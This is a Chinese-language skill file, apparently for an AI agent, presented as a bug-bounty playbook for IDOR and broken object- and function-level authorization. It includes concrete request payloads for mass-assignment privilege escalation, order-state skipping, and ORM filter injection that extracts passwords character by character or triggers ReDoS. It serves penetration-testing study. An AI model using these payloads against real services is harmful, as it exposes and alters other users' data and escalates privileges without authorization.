---
name: idor-broken-object-authorization
description: >-
  IDOR 与对象授权缺失——请求暴露对象标识符时用。
category: web
layer: technique
tags: [technique, web, idor, broken, object]
---

# 技能：IDOR / 失效的对象级授权 — 专家攻击剧本

> IDOR 是漏洞赏金中出现最多的漏洞。涵盖不易察觉的 IDOR 面、全部攻击向量（不只 URL 参数）、A-B 测试、BOLA 与 BFLA 区别、串链扩大影响，以及测试人员反复遗漏的点。

## 1. IDOR / BOLA / BFLA
| 术语 | 含义 | 影响 |
|---|---|---|
| IDOR | 不安全的直接对象引用 | 读取/修改其他用户的数据 |
| BOLA | 失效的对象级授权（OWASP API Top 10 A1） | 与 IDOR 相同，API 术语 |
| BFLA | 失效的功能级授权 | 低权限用户访问高权限功能（如管理员端点） |
关键区别：BOLA = 访问你不该拥有的**对象**（其他用户数据）；BFLA = 访问你不该被授权的**功能**（管理员 CRUD、批量操作、用户管理）。

## 2. 寻找对象 ID（所有位置）
不只看 URL 路径参数：
```text
URL 路径：       GET /api/v1/users/1234/profile
URL 查询：       GET /orders?order_id=982
请求体：         {"userId": 1234, "action": "view"}
JSON 字段：      {"resource": {"id": 5678, "type": "invoice"}}
HTTP 头：        X-User-ID: 1234
                 X-Account-ID: 9999
Cookie：         user_id=1234; account=org_5678
GraphQL 参数：   query { user(id: "1234") { ... } }
表单字段：       <input name="documentId" value="5678">
WebSocket 消息： {"event":"subscribe","channel_id":9999}
```

## 3. A-B 测试方法
1) 创建两个账户 UserA、UserB 2) 以 UserA 执行所有操作抓取所有请求（资料编辑、订单查看、密码修改、文件访问等）3) 记录 UserA 创建/访问的每个对象 ID 4) 以 UserB 登录 5) 用 UserB 的会话 token 重放 UserA 的请求 6) 若 UserB 能读/改 UserA 数据→确认 BOLA。
受害者很重要：真实漏洞目标是现有用户而非测试账户。报告证据：展示 UserA 拥有该资源，而 UserB 访问了它。

## 4. ID 类型及含义
| ID 模式 | 示例 | 备注 |
|---|---|---|
| 顺序递增整数 | id=1001 → id=1002 | 易预测，命中率高 |
| UUID v4 | 550e8400-... | 需从其他端点找到 UUID |
| UUID v1 | 基于时钟的 UUID | 时间可预测！提取时间戳/MAC |
| 来自自身数据的 GUID | 响应中可见 | 先从自己账户数据收集所有 UUID |
| 哈希 ID | md5(user_id) | 尝试对顺序整数做哈希 |
| 编码 ID | base64({"id":1001}) | 解码→修改→重新编码 |
| 复合 ID | /api/users/1/orders/5 | 两个 ID 可能可独立校验 |

## 5. 水平与垂直权限提升
水平（UserA 访问 UserB 数据，相同权限）：`GET /api/account/1234/statement` ← 你是用户 5678。
垂直（低权限访问仅管理员功能）：`POST /api/admin/users/delete`、`GET /api/admin/all-users`、`PUT /api/users/1234/role {"role":"admin"}`。
组合（低权限 IDOR 带来提权）：`GET /api/v1/users/1/details` → 读取管理员认证 token。

## 6. HTTP 方法升级
GET 被正确限制时测试所有其他动词（授权逻辑按方法实现，常忘边界情况）：
```http
GET    /api/v1/users/UserA_ID    ← 可能被阻断
POST   /api/v1/users/UserA_ID    ← 不同代码路径，可能不检查授权
PUT    /api/v1/users/UserA_ID    ← 修改其他用户数据
DELETE /api/v1/users/UserA_ID    ← 删除其他用户账户
PATCH  /api/v1/users/UserA_ID    ← 部分更新（授权检查中常被遗漏）
```

## 7. 参数污染与类型混淆
id=1234 被校验时尝试：
```text
id[]=1234&id[]=5678          ← 数组 —— 应用可能用第一个或最后一个
id=5678&id=1234              ← 重复 —— 应用可能优先第一个或最后一个
{"id": "1234"}               ← 字符串 vs 整数：命中不同代码路径
{"id": [1234]}               ← JSON 数组
{"userId": 1234, "id": 5678} ← 两个 ID 字段 —— 授权用的是哪一个？
```
JSON 类型混淆：`{"userId": "1234"}` vs `{"userId": 1234}` —— 某些 ORM 对字符串与整数处理不同。

## 8. BFLA（功能级）攻击
常见待测试端点：
```http
GET /api/v1/admin/users
DELETE /api/v1/users/{any_user_id}
PUT /api/v1/users/{user_id}/role
POST /api/v1/users/bulk-delete
GET /api/v1/export/all-data
POST /api/v1/admin/subscription/modify
GET /api/v1/admin/payments/all
GET /api/v1/reports/all-users-activity
```
发现隐藏管理员端点：1) 读 JS bundle（管理员路由常暴露在前端）2) 看 API 文档（Swagger/OpenAPI）中带 admin/internal/privileged 标签的内容 3) 枚举 `/api/v1/admin/**`、`/api/v1/manage/**`、`/api/v1/internal/**` 4) API 基础路径用 Burp "Discover Content" 5) 对比普通用户文档与管理员文档。

## 9. 间接 IDOR（引用链）
应用检查**对象 A** 权限，却不检查**被引用对象 B** 的归属。示例：UserA 可读自己消息，`GET /api/messages/1234` 检查"用户是否拥有消息 1234？"✓，但消息带附件，`GET /api/attachments/5678` 不检查"附件是否属于该用户拥有的消息？"。测试：不经父端点，直接通过 ID 访问附件/子资源。
GraphQL 变体（内联查询关联对象而无独立授权）：
```graphql
query {
  myProfile {
    followers {
      privateEmail    ← 通过关系访问其他用户的私有字段
    }
  }
}
```

## 10. 批量赋值 → 权限提升
POST/PUT 接受 JSON body 时，底层模型属性即使不在文档中也可能被设置：
```json
POST /api/v1/register
{
  "username": "attacker",
  "email": "a@evil.com",
  "password": "password",
  "role": "admin",          ← 隐藏字段
  "isAdmin": true,          ← 隐藏字段
  "verified": true,         ← 跳过邮箱验证
  "creditBalance": 9999     ← 给自己增加额度
}
```
发现隐藏字段：1) 拦截管理员"创建用户"与普通"注册"请求对比字段 2) 阅读 API 文档所有可能字段 3) 有源码则检查（GitHub、JS bundle）4) Burp 模糊测试添加常见属性名，检查 200 与 400 差异。
值得在每个可写 body 尝试的字段字典：
```text
role  isAdmin  admin  verified  plan  tier  permissions  org  owner  tenantId
```
在注册、资料更新、邀请接受，以及任何回显 body 的 PATCH 上尝试。一个字段被接受通常就够，不需整个列表返回 200。
批量/数组包装：body 为数组时同样适用 —— `[{"id":1,"role":"admin"}]` 有时绕过单对象路径的逐对象检查（与 HTTP 参数污染同根因，见 §7）。PATCH 混合 ID 列表（只有一个属于你），观察是否部分成功。

## 11. 状态机滥用（业务逻辑 IDOR）
资源有状态时（订单：`pending → confirmed → shipped → delivered`）测试能否跳过状态：
```text
PUT /api/orders/1234 {"status": "delivered"}  ← 从 "pending" 直接跳到
PUT /api/orders/1234 {"status": "refunded"}   ← 从 "pending"（跳过 shipped）
PUT /api/orders/UserA_order_id {"status": "cancelled"}  ← 以 UserB 身份
```

## 12. 快速 IDOR 清单
```text
□ 创建 2 个账户（UserA + UserB）
□ 梳理所有包含对象 ID 的 API 调用（Burp History 导出过滤）
□ 在每个端点测试所有 HTTP 动词
□ 在所有位置测试 ID：路径、body、HTTP 头、查询、Cookie
□ 尝试顺序 ID（从自己的 ID −1、+1）
□ 尝试从自己账户数据中收集的 UUID/GUID
□ 测试子资源（附件、评论、交易）
□ 直接测试管理员端点（BFLA）
□ 测试 POST/PUT body 中的额外字段（批量赋值）
□ 对比 JSON 响应字段数与文档记录的字段数（隐藏字段）
□ 测试状态/状态字段修改
```

## 13. 系统化 IDOR 测试 — 8 类
| # | 类别 | 测试方法 |
|---|---|---|
| 1 | 直接 ID 引用 | 改 URL 数字/UUID ID：/api/users/123 → /api/users/124 |
| 2 | 可预测的 UUID | UUID v1（基于时间）相邻 ID 可计算 |
| 3 | 批量/大批量操作 | /api/users/bulk?ids=123,456 —— 加入其他用户 ID |
| 4 | 导出/下载 | /export?user_id=* 泄露其他用户数据 |
| 5 | 关联对象 IDOR | 将 order.address_id 改为其他用户地址 |
| 6 | 资源替换 | 用自己的资料更新其他用户的资源 ID → 覆盖 |
| 7 | 写入型 IDOR | 用其他用户 ID 执行 PUT/PATCH/DELETE —— 改/删其数据 |
| 8 | 嵌套对象 | /api/orgs/1/users/2 —— 改组织 ID 访问其他组织用户 |
测试流程：1) 创建两账户(A、B) 2) 以 A 执行所有 CRUD，抓取所有请求 ID 3) 重放每个请求，将 A 的 ID 替换为 B 的 4) 检查 A 能否读取/修改/删除 B 的数据 5) 用数字 ID、UUID、slug、编码值测试 6) 跨 URL 路径、查询参数、JSON body、HTTP 头测试。

### 13.1 GraphQL 对象与批处理授权（原 graphql-and-hidden-parameters 正文）
授权缺口常藏在对象字段与批处理层，不只在 URL ID：
| 测点 | 判定方向 |
|---|---|
| 对象 ID 参数（如 user(id: ...)） | 替换为 B 用户 ID，按 A-B 基线检查读/改/删 |
| 关联对象字段 | 较弱的关联字段可能绕过主对象授权，逐个嵌套字段比对 |
| 仅管理员可用的类型字段 | 从 schema/文档对比得到，按 BFLA 口径验证普通账号能否写入 |
| 登录/对象获取的批处理数组 | 观察认证判定与速率限制是否按数组元素分别计算 |
分工：schema 与隐藏字段发现留在 [api-recon](../api-recon/SKILL.md)；批处理改变认证或限流行为转 [jwt-oauth-token-attacks](../jwt-oauth-token-attacks/SKILL.md) 认证边界小节。

## 14. ORM 过滤链泄露
Django ORM 过滤注入：`User.objects.filter(**request.data)`，攻击者发 `{"password__startswith": "a"}` → `WHERE password LIKE 'a%'`：
```text
POST /api/users/
{"username": "admin", "password__startswith": "a"}   → 200（匹配）
{"username": "admin", "password__startswith": "b"}   → 404（不匹配）
{"author__user__password__startswith": "a"}   ← 关系遍历 Author→User→password
{"email__regex": "^(a+)+$"}  ← MySQL 上正则造成 ReDoS，CPU 飙升
```
逐字符遍历字符集提取。
Prisma 过滤注入：`prisma.user.findMany({ where: req.body })`，攻击者发送嵌套 include/select：
```json
{
  "include": {
    "posts": {
      "include": {
        "author": {
          "select": {"password": true}
        }
      }
    }
  }
}
```
通过关系遍历泄露 password 字段。
Ransack（Ruby on Rails）：Ransack 允许通过查询参数使用搜索谓词：
```text
GET /users?q[password_cont]=admin     → WHERE password LIKE '%admin%'
GET /users?q[password_start]=a        → 统计结果数
GET /users?q[password_start]=ab       → 逐步收窄
```
工具：plormber（自动化 Ransack 提取）。
